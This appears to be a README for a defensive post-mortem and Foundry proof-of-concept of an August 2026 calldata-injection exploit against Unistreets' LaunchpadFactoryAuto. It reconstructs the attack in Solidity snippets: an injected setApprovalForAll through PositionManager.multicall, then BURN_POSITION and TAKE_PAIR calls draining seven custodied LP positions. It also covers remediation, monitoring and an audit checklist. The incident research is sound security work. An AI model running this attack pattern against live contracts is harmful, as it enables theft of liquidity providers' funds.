# Unistreets LaunchpadFactoryAuto — Arbitrary Calldata Injection and Factory-Wide LP Custody

![tests](https://github.com/airsyahexel-cell/unistreets-poc/actions/workflows/test.yml/badge.svg)
![Foundry](https://img.shields.io/badge/Foundry-1.10.1-yellow)
![Solidity](https://img.shields.io/badge/Solidity-0.8.24-363636)
![License](https://img.shields.io/badge/license-MIT-blue)

**One permissionless `launch()`, seven LP positions, and a ~$17,750 post-mortem and Foundry PoC.**

On **6 August 2026**, an attacker drained **17,743.907229 USDC** and **0.007209570881911319 WETH** from Unistreets' `LaunchpadFactoryAuto` on Ethereum mainnet. The factory let anyone call `launch()` with two caller-supplied byte strings, `initCalldata` and `modifyCalldata`, and forwarded both **verbatim** into Uniswap V4's `PositionManager.multicall`. `multicall` self-delegatecalls every entry, so the factory remained `msg.sender` for each forwarded call. The factory was also the ERC-721 owner of every launch's LP position.

The attacker passed `setApprovalForAll(attackerContract, true)` as `modifyCalldata`. The PositionManager executed it **as the factory**, granting the attacker's helper contract operator rights over every LP NFT the factory custodied. The helper then burned seven victim positions with `BURN_POSITION` + `TAKE_PAIR` and forwarded the USDC and WETH to the attacker EOA. The factory's custody count fell from **15 to 8**; no new position was minted by the throwaway launch.

This repository is an independent, defensive reconstruction. It contains:

- an **exact Ethereum-mainnet fork replay** at block `25,692,310`, asserting the historical **17,743.907229 USDC + 0.007209570881911319 WETH** gain and the **15 -> 8** custody change;
- a deterministic local Foundry harness that preserves the critical `multicall` self-delegatecall semantics;
- a vulnerable factory reconstruction, a **selector-guarded** variant that is still exploitable, and a fully fixed typed-call factory;
- seven local regression tests plus one optional mainnet fork test;
- a detailed post-mortem, a test matrix, and an audit checklist for launchpad calldata forwarding and NFT custody.

> **Disclaimer:** This is security research and educational material. The harness is intended for local tests and forked historical state only. Do not use it against live contracts you do not own or have permission to test. The author is not responsible for misuse.

---

## TL;DR

| Item | Value |
|---|---|
| Chain | Ethereum mainnet (chain ID `1`) |
| Date | 2026-08-06 00:27:47 UTC |
| Loss | **17,743.907229 USDC** + **0.007209570881911319 WETH** (~$17,750) |
| Victim | `LaunchpadFactoryAuto` at [`0xFB60CD0B...6aD825`](https://etherscan.io/address/0xFB60CD0B36aD4bD839b91767a6Ad9055AB6aD825) |
| Uniswap V4 PositionManager | [`0xbD216513...64ee9e`](https://etherscan.io/address/0xbD216513d74C8cf14cf4747E6AaA6420FF64ee9e) |
| Uniswap V4 PoolManager | [`0x000000000004444c5DC75cB358380D2e3dE08A90`](https://etherscan.io/address/0x000000000004444c5DC75cB358380D2e3dE08A90) |
| Attack tx | [`0x9583e95d...36d14`](https://etherscan.io/tx/0x9583e95d5c88c7966e269197f4b09022f26b7a27ad2c13660dda6774e3136d14) |
| Block | `25,692,311` |
| Attacker EOA | [`0xc94e23C5...5076`](https://etherscan.io/address/0xc94e23C58b9b2998eDB7ABC8F99393FEaD985076) |
| Attack helper (created in the tx) | [`0xc7d8c70f...6b77`](https://etherscan.io/address/0xc7d8c70f4349acc55409800c8768e801b7556b77) |
| Factory custody before / after | **15 / 8** LP NFTs |
| Positions burned | **7** factory-custodied Uniswap V4 LP positions |
| Root cause | Unvalidated caller calldata forwarded to `PositionManager.multicall` with the factory as `msg.sender`; factory-wide NFT custody |
| Fix | Typed calls; never forward caller-controlled calldata as the factory; per-launch custody; no operator approvals |

### Quick start

```bash
forge build

# Local regression suite. No RPC required.
forge test --no-match-contract ForkReplayTest -vv

# Optional: exact historical replay. Requires an Ethereum archive RPC.
export ETH_RPC_URL="https://..."
forge test --match-contract ForkReplayTest -vv
```

On PowerShell:

```powershell
$env:ETH_RPC_URL = "https://..."
forge test --match-contract ForkReplayTest -vv
```

The local suite needs no RPC. The fork suite skips itself when `ETH_RPC_URL` is absent. Never commit the RPC URL.

---

## 1. Background: permissionless launches and factory custody

Unistreets' `LaunchpadFactoryAuto` is a permissionless token-launch factory. A caller supplies:

- a `Params` struct (token name, symbol, supply, paired stock, seed amount, salt, metadata);
- `initCalldata`, intended to initialize the Uniswap V4 pool;
- `modifyCalldata`, intended to modify the launch position;
- a `SeedBuys` struct for the initial buy.

The factory deploys a launch token, initializes a V4 pool, mints an LP position, and **keeps the LP NFT in factory custody**. The launch's liquidity is therefore owned by the factory, not by the launcher. That custody model is the second half of the incident: the factory is a single, highly privileged ERC-721 owner for every launch.

The vulnerable forwarding pattern, reconstructed from the verified source and the on-chain trace, is:

```solidity
bytes[] memory calls = new bytes[](2);
calls[0] = initCalldata;
calls[1] = modifyCalldata;

IPositionManager(POSITION_MANAGER).multicall(calls);
```

`PositionManager.multicall` is not a normal multicall. It **self-delegatecalls** each entry:

```solidity
(bool success, ) = address(this).delegatecall(data[i]);
```

Delegatecall preserves `msg.sender`. When the factory calls `multicall`, every forwarded entry executes with:

- `address(this) == PositionManager`;
- `msg.sender == factory`.

The factory therefore speaks to the PositionManager with all of the PositionManager's own storage and all of the factory's ERC-721 ownership rights. Any selector the PositionManager exposes is reachable, including `setApprovalForAll` and `modifyLiquidities`.

---

## 2. Root cause

The incident is the composition of three defects. Fixing any one of them would have prevented the loss.

### 2.1 Arbitrary external call / calldata injection

`launch()` is `external payable` and fully permissionless. It does not validate:

- the target of the forwarded call (the PositionManager is fixed, but the selector is not);
- the selector;
- the arguments;
- the inner V4 actions encoded inside `modifyLiquidities`.

The caller can therefore make the factory call **any PositionManager function**. The factory is a confused deputy: it has the authority, and the attacker supplies the instruction.

### 2.2 Factory-wide LP custody

Every launch's LP NFT is owned by the factory. The PositionManager's authorization check for a position is therefore:

```solidity
require(
    msg.sender == ownerOf(tokenId) || isApprovedForAll(ownerOf(tokenId), msg.sender),
    "not authorized"
);
```

For every factory-custodied position, `ownerOf(tokenId) == factory`. If an attacker can make the factory call `setApprovalForAll(attacker, true)`, the attacker becomes an operator for **all** of them at once. There is no per-launch isolation.

### 2.3 A direct path to burn

Once approved, the attacker does not need any special factory function. The PositionManager exposes `modifyLiquidities`, and the V4 action set includes:

- `BURN_POSITION` (`0x03`);
- `TAKE_PAIR` (`0x11`).

A single `modifyLiquidities` call with those two actions burns a position and sends both currencies to the attacker's recipient. The attack helper repeats this for each victim position.

### 2.4 The injected payload

The attacker's `modifyCalldata` was the ABI encoding of:

```solidity
posm.setApprovalForAll(attackContract, true);
```

The factory forwarded it. The PositionManager executed it as the factory. The resulting on-chain state is visible at the exploit block:

```text
isApprovedForAll(factory, attackContract) == true
isApprovedForAll(factory, attackerEOA)    == false
```

The helper contract, not the EOA, was the operator. The helper burned the positions and forwarded the liquid proceeds to the EOA.

---

## 3. On-chain evidence

The exploit transaction is a contract creation: the attacker EOA deployed the helper at `0xc7d8c70f4349acc55409800c8768e801b7556b77`, and the helper executed the attack. The transaction carried 8,537 bytes of init code, used 2,534,116 gas, emitted 42 logs, and succeeded.

| Check | Value |
|---|---|
| Block timestamp | `1785976067` = **2026-08-06 00:27:47 UTC** |
| Attacker USDC before | `0` |
| Attacker WETH before | `0` |
| Attacker USDC after | `17,743.907229` USDC |
| Attacker WETH after | `0.007209570881911319` WETH |
| Factory PositionManager balance before | `15` |
| Factory PositionManager balance after | `8` |
| Net positions burned | `7` |
| New position minted by the throwaway launch | none (`nextTokenId` unchanged at `364584`) |
| Factory -> helper operator approval | `true` |
| Factory -> attacker EOA operator approval | `false` |

### 3.1 The seven victim positions

The seven positions and their currencies, taken from the incident trace:

| Token ID | currency0 | currency1 |
|---:|---|---|
| `360162` | `0x3Bf4118F8862857872e6c13f87743Ab05a52Bc7D` | USDC |
| `364347` | USDC | `0xAa145d7f316e0EaC3DDb163331CA770F2eb5307f` |
| `360385` | `0x954727c49CBD6e2432E7Ad7533232b53e2dc81FC` | WETH |
| `363137` | `0xBac02f09e4A734086184064acf885d6C9e686c57` | WETH |
| `363145` | WETH | `0xd096a97331331D1eAeBFFb4EDCC48C74D8E04d70` |
| `363678` | `0x3Fd263E3baDea86b6dAC10f331A60949E75657e6` | WETH |
| `364293` | `0x593Cc7d69be66Fa37746DB9437baD571EE3D36e9` | WETH |

At block `25,692,310`, every one of these token IDs returned the factory from `ownerOf`. The factory's total PositionManager balance was 15; the attacker burned seven, leaving eight. The other positions were not touched.

### 3.2 The throwaway CPOC launch

The attack used the same salt as the incident:

```text
0xbd28cbac70a00af863747d3d417bf978587d808789d912874b92f6f45c473354
```

The factory's `predict(salt)` returned the CPOC clone at `0x3d8A2F4c522D7A6dac89820fC669D6552F25988E`. The launch deployed the token and initialized the CPOC/WETH pool, but **did not mint an LP position** because there were no seed buys (`totalPayIn == 0`). This is why the custody count after the attack is 8, not 9: seven burns, no new mint.

The important part of the CPOC launch was not the token. It was the `modifyCalldata` side effect: the operator approval.

---

## 4. Attack walkthrough

The reconstruction in [`src/UnistreetsForkAttack.sol`](src/UnistreetsForkAttack.sol) follows the on-chain trace with ordinary typed calls. It does not replay the raw transaction bytecode and does not redeploy the original helper.

### Step 1: launch a throwaway token with an injected approval

```solidity
address cpoc = FACTORY.predict(SALT);
PoolKey memory key = PoolKey(cpoc, WETH, 10_000, 200, address(0));

bytes memory initCalldata =
    abi.encodeWithSelector(IPositionManager.initializePool.selector, key, SQRT_PRICE_1_1);
bytes memory modifyCalldata =
    abi.encodeWithSelector(IPositionManager.setApprovalForAll.selector, address(this), true);

FACTORY.launch(p, initCalldata, modifyCalldata, emptySeedBuys);
```

Inside `launch()`:

1. the factory deploys the CPOC clone;
2. the factory calls `posm.multicall([initCalldata, modifyCalldata])`;
3. `multicall` delegatecalls `initializePool` and then `setApprovalForAll`;
4. both execute with `msg.sender == factory`;
5. the factory is now approving the attack helper as an operator for every position it owns.

### Step 2: burn each victim position

```solidity
bytes memory actions = abi.encodePacked(uint8(0x03), uint8(0x11)); // BURN_POSITION, TAKE_PAIR
bytes[] memory params = new bytes[](2);
params[0] = abi.encode(tokenId, uint128(0), uint128(0), bytes(""));
params[1] = abi.encode(currency0, currency1, address(this));

posm.modifyLiquidities(abi.encode(actions, params), block.timestamp + 300);
```

The PositionManager sees the attack helper as an approved operator. It burns the position and sends both currencies to the helper.

### Step 3: forward the liquid proceeds

```solidity
IERC20(USDC).transfer(owner, IERC20(USDC).balanceOf(address(this)));
IERC20(WETH).transfer(owner, IERC20(WETH).balanceOf(address(this)));
```

The seven positions also contained illiquid launch tokens. Those stay in the helper, matching the incident's treatment of the memecoin side of the positions. The USD-denominated loss is the USDC and WETH that reached the attacker EOA.

---

## 5. Repository layout

```text
unistreets-poc/
├── foundry.toml
├── src/
│   ├── LaunchpadFactoryBase.sol              # shared token/clone/custody plumbing
│   ├── LaunchpadFactoryAuto.sol              # vulnerable reconstruction
│   ├── LaunchpadFactoryAutoSelectorGuarded.sol # partial fix: outer selector allowlist
│   ├── LaunchpadFactoryAutoFixed.sol         # typed-call reference fix
│   ├── LaunchToken.sol                       # EIP-1167 clone target
│   ├── UnistreetsLocalAttack.sol             # local attack helper
│   ├── UnistreetsForkAttack.sol              # exact mainnet replay helper
│   ├── interfaces/
│   │   ├── IERC20.sol
│   │   ├── IMockPositionManager.sol
│   │   ├── IPositionManager.sol
│   │   └── IUnistreetsFactory.sol
│   └── mocks/
│       ├── MockERC20.sol
│       └── MockPositionManager.sol
├── test/
│   ├── Unistreets.t.sol                      # seven local regression tests
│   └── ForkReplay.t.sol                      # optional exact mainnet replay
├── .env.example
├── .gitignore
├── .gitattributes
├── LICENSE
├── NOTICE.md
└── README.md
```

---

## 6. Local harness

The local harness is designed to preserve the one property that matters most: **`multicall` self-delegatecalls, so the factory remains `msg.sender`.** Everything else is simplified for deterministic testing.

### 6.1 MockPositionManager

[`src/mocks/MockPositionManager.sol`](src/mocks/MockPositionManager.sol) models:

- ERC-721-style ownership and `balanceOf`;
- operator approvals via `setApprovalForAll` / `isApprovedForAll`;
- pool initialization;
- `multicall(bytes[])` with `address(this).delegatecall(data[i])`;
- `modifyLiquidities` with the real V4 action bytes for `BURN_POSITION` (`0x03`) and `TAKE_PAIR` (`0x11`);
- position custody and token transfers.

It uses token amounts instead of V4 liquidity math. `mintPosition` is a **harness-only** helper; the real PositionManager does not expose it. The action encoding and the authorization check match the real ABI shape.

### 6.2 Factories

| Contract | Behavior | Test result |
|---|---|---|
| `LaunchpadFactoryAuto` | Forwards caller `initCalldata` and `modifyCalldata` to `posm.multicall` | Exploitable |
| `LaunchpadFactoryAutoSelectorGuarded` | Allows only `initializePool` and `modifyLiquidities` selectors | **Still exploitable** via inner `BURN_POSITION` + `TAKE_PAIR` |
| `LaunchpadFactoryAutoFixed` | Typed `PoolKey` + `sqrtPriceX96`; builds the call itself; no `multicall`; no caller calldata | Blocks the injection |

The selector-guarded variant is the most important negative result. A superficial allowlist that checks only the **outer** selector still lets the attacker encode a destructive V4 action inside `modifyLiquidities`. Because the PositionManager executes the call as the factory, the factory's own ownership authorizes the burn. **Selector allowlists are not action validation.**

### 6.3 Test matrix

| Test | What it proves |
|---|---|
| `testCustodyBeforeAttack` | Three victim positions are owned by the factory; the PositionManager holds the exact USDC/WETH. |
| `testInjectionGrantsOperator` | A permissionless `launch()` can make the factory call `setApprovalForAll(attacker, true)`. |
| `testExploitDrainsCustodiedPositions` | The attacker burns all three victim positions and receives the exact incident amounts. |
| `testSelectorGuardStillExploitable` | An outer-selector allowlist that permits `modifyLiquidities` is bypassed with inner burn/take actions. |
| `testFullyFixedLaunchStillWorks` | The typed-call factory still creates a normal custodied position. |
| `testFullyFixedBlocksInjection` | A direct burn by an unapproved attacker reverts; a malicious hook key is rejected. |
| `testFuzzFixedRejectsHooks` | The fixed factory rejects arbitrary hook addresses across 256 fuzz runs. |
| `testForkReplay` | Exact historical replay against Ethereum mainnet state. |

### 6.4 Local output

```text
Ran 7 tests for test/Unistreets.t.sol:UnistreetsTest
[PASS] testCustodyBeforeAttack() (gas: 81790)
[PASS] testExploitDrainsCustodiedPositions() (gas: 1868864)
[PASS] testFullyFixedBlocksInjection() (gas: 730984)
[PASS] testFullyFixedLaunchStillWorks() (gas: 614704)
[PASS] testFuzzFixedRejectsHooks(address) (runs: 256, ...)
[PASS] testInjectionGrantsOperator() (gas: 316615)
[PASS] testSelectorGuardStillExploitable() (gas: 2702764)
```

The exploit test logs:

```text
local attacker USDC gain: 17743.907229
local attacker WETH gain: 0.007209570881911319
local factory custody after: 0
```

The local harness uses three victim positions: two USDC positions and one WETH position. Their pay-asset amounts sum to the exact incident loss.

---

## 7. Exact fork replay

[`test/ForkReplay.t.sol`](test/ForkReplay.t.sol) selects Ethereum mainnet at block `25,692,310`, the parent of the exploit block. It asserts:

- the attacker EOA starts with zero USDC and zero WETH;
- the factory owns all seven victim token IDs;
- the factory's PositionManager balance is 15;
- after the attack, the attacker gained exactly `17,743.907229 USDC` and `0.007209570881911319 WETH`;
- the factory's custody count is 8;
- the factory has approved the attack helper as an operator.

Command:

```bash
export ETH_RPC_URL="https://..."
forge test --match-contract ForkReplayTest -vv
```

Output:

```text
Ran 1 test for test/ForkReplay.t.sol:ForkReplayTest
[PASS] testForkReplay() (gas: 2912590)
Logs:
  attacker USDC gain: 17743.907229
  attacker WETH gain: 0.007209570881911319
  factory custody before: 15
  factory custody after: 8
```

The fork test does not depend on the local factory reconstruction. It calls the real `LaunchpadFactoryAuto` and the real Uniswap V4 `PositionManager`. It is the strongest evidence in the repository.

When `ETH_RPC_URL` is absent, the suite reports:

```text
[SKIP: skipped] setUp() (gas: 0)
Suite result: ok. 0 passed; 0 failed; 1 skipped
```

---

## 8. Remediation

### 8.1 Primary fix: stop forwarding caller-controlled calldata

Do not pass user bytes into a contract where the factory is `msg.sender`. Build the call from typed parameters:

```solidity
function launch(
    Params calldata p,
    PoolKey calldata key,
    uint160 sqrtPriceX96,
    SeedBuys calldata sb
) external payable returns (address token) {
    require(key.hooks == address(0), "hooks not allowed");
    require(key.currency0 < key.currency1, "unsorted currencies");
    require(key.currency0 == token || key.currency1 == token, "token not in pool");
    require(key.currency0 == p.pairedStock || key.currency1 == p.pairedStock, "paired stock not in pool");

    positionManager.initializePool(key, sqrtPriceX96);
    // ... mint the position with an internally constructed action ...
}
```

The fixed reference in [`src/LaunchpadFactoryAutoFixed.sol`](src/LaunchpadFactoryAutoFixed.sol) validates the pool key, forbids hooks, and never calls `multicall` or `setApprovalForAll`. It still custodies the LP NFT, but no caller can make the factory grant operator rights or burn a position.

### 8.2 If arbitrary calls are unavoidable

If a launch flow genuinely needs caller-supplied calldata, validate **all** of the following:

1. **Target**: only the intended PositionManager.
2. **Outer selector**: only the expected entry point.
3. **Arguments**: decode and validate every parameter.
4. **Inner actions**: for `modifyLiquidities`, decode the action bytes and allow only the minimum set (for example, `MINT_POSITION` and `SETTLE_PAIR`). Reject `BURN_POSITION`, `TAKE_PAIR`, `SET_APPROVAL_FOR_ALL`, and any action that moves value to a caller-chosen recipient.
5. **Recipient**: never let the caller choose an arbitrary recipient for factory-owned value.
6. **Deadline and slippage**: bound them and enforce them on-chain.

The selector-guarded test in this repository shows why step 4 is mandatory. Checking only the outer selector is not enough.

### 8.3 Reduce custody authority

Factory-wide custody turns every launch into shared collateral. Prefer:

- a **per-launch custody contract** that owns only that launch's LP NFT;
- a **per-launch operator** that can act only on that position;
- a factory that never holds operator rights over user positions;
- a migration path that lets launchers claim or transfer their positions.

If factory-wide custody is unavoidable, treat the factory as a high-value signer:

- no arbitrary calls;
- no `setApprovalForAll`;
- no `multicall` with caller data;
- a timelock and monitoring on every approval;
- an emergency pause that does not depend on the compromised path.

### 8.4 Monitoring and incident response

- Alert on `ApprovalForAll(owner = factory, operator = any)` events.
- Alert on `Transfer(factory, 0x0, tokenId)` burns of factory-custodied positions.
- Track `PositionManager.balanceOf(factory)`; a sudden drop is an incident.
- On detection: pause launches, revoke operator approvals, migrate custody, and publish the affected token IDs.
- Do not rely on the attacker returning funds; the helper can forward everything in the same transaction.

---

## 9. Audit checklist for launchpads

- [ ] Does `launch()` accept arbitrary `bytes`?
- [ ] Is any caller-supplied calldata forwarded to a contract where the factory is `msg.sender`?
- [ ] Does the target expose `multicall` with self-delegatecall?
- [ ] Can the caller reach `setApprovalForAll`, `approve`, `transferFrom`, or `modifyLiquidities`?
- [ ] Are V4 inner actions decoded and allowlisted, not just the outer selector?
- [ ] Who owns the LP NFT after launch: the factory, the launcher, or a per-launch contract?
- [ ] Can one launch's compromise affect every other launch?
- [ ] Are operator approvals ever granted by the factory?
- [ ] Is there a monitor for `ApprovalForAll` and factory-owned NFT burns?
- [ ] Does the fixed path still support legitimate launches, and is it covered by a regression test?

---

## 10. Limitations and non-goals

- The local factory is an **editorial reconstruction** of the launch and custody path. It is not a byte-for-byte copy of the verified `LaunchpadFactoryAuto` source. The fork test exercises the real contract.
- The local PositionManager uses token amounts and a harness-only `mintPosition`; it does not reimplement V4's full liquidity, delta, and settlement accounting. The `multicall` delegatecall semantics, the ERC-721 authorization check, and the `BURN_POSITION`/`TAKE_PAIR` action bytes are preserved.
- The local harness uses EIP-1167 clones for launch tokens. The real factory's token deployment may differ; the exploit does not depend on it.
- The repository does not contain a live exploit, a mainnet deployment script, or any private key. The fork test runs only against historical state supplied by the operator's archive RPC.
- The exact USD value depends on the WETH price at the incident timestamp. The token amounts are exact; the ~$17,750 figure is the public tracker estimate.

---

## 11. References

- DeFiHackLabs reproduction: [`UnistreetLaunchpad_exp.sol`](https://github.com/SunWeb3Sec/DeFiHackLabs/blob/main/src/test/2026-08/UnistreetLaunchpad_exp.sol)
- Etherscan exploit transaction: [`0x9583e95d...36d14`](https://etherscan.io/tx/0x9583e95d5c88c7966e269197f4b09022f26b7a27ad2c13660dda6774e3136d14)
- ChainClarity incident note: [Unistreet Launchpad forwards caller calldata as itself](https://chainclarity.cc/scam-database/unistreet-launchpad-forwards-caller-calldata-as-itself-handing-over-every-custodied-lp-position/)
- Alphaday exploit analysis: [UnistreetLaunchpad exploit analysis](https://alphaday.com/security/exploits/unistreetlaunchpad-exploit-analysis)
- Olympix analysis: [Unistreet Launchpad's $17.8K loss](https://olympix.security/exploits/unistreet-launchpads-17-8k-loss-and-how-olympix-would-have-prevented-it)
- Uniswap V4 `PositionManager` and actions: [Uniswap v4-core](https://github.com/Uniswap/v4-core)
- Solidity `delegatecall` semantics: [Solidity docs](https://docs.soliditylang.org/en/latest/introduction-to-smart-contracts.html#delegatecall-and-libraries)
- EIP-1167 minimal proxy: [EIP-1167](https://eips.ethereum.org/EIPS/eip-1167)
- OpenZeppelin Clones: [Clones.sol](https://github.com/OpenZeppelin/openzeppelin-contracts/blob/master/contracts/proxy/Clones.sol)

---

## License

MIT. See [`LICENSE`](LICENSE) and [`NOTICE.md`](NOTICE.md).
